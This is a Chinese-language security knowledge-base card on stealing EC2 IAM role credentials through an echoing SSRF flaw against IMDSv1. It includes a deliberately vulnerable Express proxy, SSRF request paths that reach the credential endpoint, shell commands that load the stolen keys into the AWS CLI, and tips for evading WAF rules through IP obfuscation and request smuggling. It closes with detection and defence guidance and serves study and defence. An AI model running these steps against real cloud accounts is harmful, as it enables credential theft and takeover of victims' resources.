---
id: cloud-metadata-ssrf-imdsv1-iam-credential
title: 回显型 SSRF 经 EC2 IMDSv1 读取 IAM 临时凭证并调用 AWS API 接管资源
type: scenario
domain: cloud
path: cloud/metadata
technique: ssrf-imdsv1-iam-credential
tags:
- cloud
- aws
- ec2
- imdsv1
- ssrf
- metadata
- credential
- s3
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1221
  verified_at: '2026-12-14T06:00:30+08:00'
  notes: 已对照原文全文及12张图片核对；IMDSv1纯GET与IMDSv2卡触发条件不同，去重结论成立；无来源泄漏字段
url: /docs/cloud/metadata/cloud-metadata-ssrf-imdsv1-iam-credential/
draft: false
kb_aliases:
- EC2 IMDSv1 SSRF
- iam/security-credentials
- 169.254.169.254 临时凭证
- AWS 实例角色凭证窃取
- InstanceCredentialExfiltration
---

## 一句话结论

目标 EC2 实例启用 IMDSv1 且绑定了 IAM 角色时，一个可回显的 SSRF 入口就足以依次读取 `/latest/meta-data/iam/info`（得到角色名）与 `/latest/meta-data/iam/security-credentials/<role>`（得到临时凭证三元组），把凭证配给 AWS CLI 即可直接以该角色身份调用 AWS API（如列出/读取 S3 桶），接管实例角色权限。

## 原理

- EC2 元数据服务（IMS）监听链路本地地址 `169.254.169.254`，实例被隐式信任：IMDSv1 下无需任何请求头或身份认证，实例内进程（包括 Web 服务）直接 GET 即可读取。
- 实例绑定 IAM 角色（经 instance profile）后，IMS 会代实例向 AWS STS 换取临时凭证并缓存，每 6 小时左右轮换一次。因此能读 IMS 的进程等价于拥有该角色权限。
- SSRF 让存在缺陷的服务端（如把用户传入 url 直接抓取并回显的图片代理/URL 预览接口）代替攻击者发出请求，绕过"只有实例内部能访问元数据地址"的边界；可回显（响应原样返回给攻击者）时即可读出 JSON 凭证。
- 原文把可利用条件归纳为三点：可注入（能控制服务端请求的目标 URL）、可处理（应用按 payload 真正向 IMS 发请求）、可回显（攻击者能观察 IMS 响应）。只有前两点时属于盲 SSRF，通常无法直接读出凭证。
- 角色名可经 `/latest/meta-data/iam/info` 的 `InstanceProfileArn`（形如 `arn:aws:iam::<account>:instance-profile/<role>`）或 `/latest/meta-data/iam/security-credentials/` 目录列出；随后读取同名凭证端点，返回 `AccessKeyId`（以 `ASIA` 开头的临时密钥）、`SecretAccessKey`、`Token`、`Expiration`。
- 凭证是 STS 签发的会话凭证，在有效期内可在 AWS 基础设施之外使用（2017 年 PrivateLink 之前云内 API 调用本就经公网路由），所以攻击者从外部主机即可调用 AWS API，危害不限于实例本身。

## 触发条件

- 存在可回显的 SSRF（URL 抓取、图片代理、webhook、文件导入等），且能控制完整 URL（主机+路径）。
- 服务端可访问 `169.254.169.254`（未在出站策略/容器网络层阻断链路本地地址）。
- 实例使用 IMDSv1（未强制 IMDSv2 token），或同时兼容 IMDSv1；若强制 IMDSv2 且 SSRF 不能自定义方法与请求头，则不成立（需改用可转发方法与头的代理入口）。
- 实例绑定了 IAM 角色（否则无可窃取凭证）；角色权限决定最终危害范围。

## 利用步骤

1. 用 SSRF 入口探测元数据根路径，确认可回显且 IMS 可达，例如 `?url=http://169.254.169.254/latest/meta-data/`。
2. 读取 `http://169.254.169.254/latest/meta-data/iam/info`，从返回的 `InstanceProfileArn` 中取出角色名（或请求 `/latest/meta-data/iam/security-credentials/` 列出角色名）。
3. 读取 `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>`，拿到 `AccessKeyId`/`SecretAccessKey`/`Token`。
4. 在本地把三个值写入环境变量（`AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN`），用 `aws sts get-caller-identity` 确认身份。
5. 按角色权限枚举资源，例如 `aws s3 ls` 列出桶；后续可读对象、调 STS 换更长权限角色或横向到同账号其他服务。

## PoC

```javascript
// 等价原文靶场的 Node.js Express SSRF 入口（无输入校验、响应原样回显）
const request = require('request');
app.get('/avatar', function (req, response) {
  request.get(req.query['url']).pipe(response);
});
```

```text
# 1) 发现角色名
GET /avatar?url=http://169.254.169.254/latest/meta-data/iam/info
-> {"Code":"Success", ..., "InstanceProfileArn":"arn:aws:iam::<account>:instance-profile/<role>", ...}

# 2) 读取临时凭证
GET /avatar?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
-> {"Code":"Success","Type":"AWS-HMAC","AccessKeyId":"ASIA...","SecretAccessKey":"...","Token":"...","Expiration":"..."}
```

```bash
# 3) 使用窃取的临时凭证调用 AWS API
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...
aws sts get-caller-identity
aws s3 ls
```

## 变体与关联

- 变体：实例强制 IMDSv2 时，若代理入口可转发 HTTP 方法与自定义头，可先 `PUT /latest/api/token` 再带 `X-aws-ec2-metadata-token` 读取，参见 [[cloud-metadata-ssrf-imdsv2-token-credential]]。
- 变体：容器环境（ECS/Fargate）用 `169.254.170.2` 与 `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`，参见 [[cloud-metadata-ecs-fargate-container-credential-env-endpoint]]；GCP 元数据需 `Metadata-Flavor: Google` 头，纯 GET SSRF 通常打不通。
- 变体：检测规避可用 IP 进制混淆（如 `169.0xfe.0251.254` 等价 `169.254.169.254`）、请求分割（request splitting）与 HTTP desync 请求走私，使基于静态字符串/正则的 WAF、IDS 规则失配。
- 关联：云上检测盲区与规则细节见 [[defense-detection-aws-ssrf-imds-detection]]；通用云元数据 SSRF 手法见 [[web-generic-ssrf-cloud-metadata]]。
- 边界：实例禁用 IAM 角色、强制 IMDSv2 且入口不能改方法/头、出站阻断链路本地地址、或 SSRF 无可回显通道时，本手法不成立或退化为盲打。

## 检测与防御

- 检测：应用日志/代理日志中出现 URL 参数指向 `169.254.169.254` 或路径含 `iam/security-credentials`；出站连接日志出现到链路本地地址的 HTTP 请求。云原生侧 GuardDuty 看不到 SSRF 本身，只在凭证被实例外部使用后报 `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration`。
- 防御：强制 IMDSv2 并把 `HttpPutResponseHopLimit` 设为 1；不需要 AWS API 的实例不绑 IAM 角色，绑定时按最小权限收敛策略；出站阻断链路本地地址；URL 抓取类接口做目标白名单；主机层用 iptables/auditd 监控非预期进程对 `169.254.169.254` 的连接（详见关联检测卡）。
